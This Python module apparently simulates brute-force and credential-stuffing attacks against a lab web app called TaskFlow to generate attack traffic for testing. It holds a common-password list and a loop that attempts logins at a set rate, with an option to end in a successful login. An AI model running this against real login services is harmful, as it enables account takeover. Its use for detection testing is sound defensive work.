"""Brute-force / credential-stuffing simulator (lab use against your own TaskFlow).

    python -m attack_sim.brute_force --source-ip 127.0.0.66 --username user010 --attempts 40
    python -m attack_sim.brute_force --stuffing --attempts 60            # many usernames
    python -m attack_sim.brute_force --username victim --success-password 'Victim123'   # ends with a valid login
"""
from __future__ import annotations

import argparse
import random
import time

from .common import TaskFlowClient, default_target, sim_session

PASSWORDS = ["123456", "password", "qwerty", "letmein", "admin123", "welcome1", "Passw0rd", "iloveyou", "monkey",
             "dragon", "football", "baseball", "abc123", "111111", "sunshine", "master", "trustno1", "shadow",
             "superman", "michael", "Summer2026", "Winter2026", "P@ssword1", "changeme"]


def run(source_ip: str = "127.0.0.66", username: str = "admin", attempts: int = 40, rate: float = 5.0,
        stuffing: bool = False, success_password: str | None = None, base: str | None = None,
        scenario: str = "brute_force", label: str = "brute_force", keep_alive: bool = False) -> dict:
    base = base or default_target()
    c = TaskFlowClient(base, source_ip, keep_alive=keep_alive, agent="tool")
    codes: dict[int, int] = {}
    with sim_session(scenario, label, source_ip):
        for i in range(attempts):
            # stuffing names never collide with the simulated benign accounts (user001-user099)
            user = (f"{random.choice(['admin', 'test', 'guest', 'info', 'sales', 'oracle', 'dev', 'user'])}"
                    f"{random.randint(500, 9999)}") if stuffing else username
            pw = random.choice(PASSWORDS) + (str(random.randint(0, 99)) if stuffing else "")
            try:
                r = c.login(user, pw)
                codes[r.status_code] = codes.get(r.status_code, 0) + 1
            except Exception:
                codes[-1] = codes.get(-1, 0) + 1
            time.sleep(1.0 / rate if rate > 0 else 0)
        compromised = None
        if success_password:
            r = c.login(username, success_password)
            compromised = r.ok
            if r.ok:
                c.get("/api/dashboard")
                c.get("/api/profile")
    return {"source_ip": source_ip, "attempts": attempts, "responses": codes, "compromised": compromised}


if __name__ == "__main__":
    ap = argparse.ArgumentParser(description=__doc__)
    ap.add_argument("--source-ip", default="127.0.0.66")
    ap.add_argument("--username", default="admin")
    ap.add_argument("--attempts", type=int, default=40)
    ap.add_argument("--rate", type=float, default=5.0, help="attempts per second")
    ap.add_argument("--stuffing", action="store_true")
    ap.add_argument("--success-password", default=None)
    ap.add_argument("--target", default=None)
    a = ap.parse_args()
    print(run(a.source_ip, a.username, a.attempts, a.rate, a.stuffing, a.success_password, a.target))
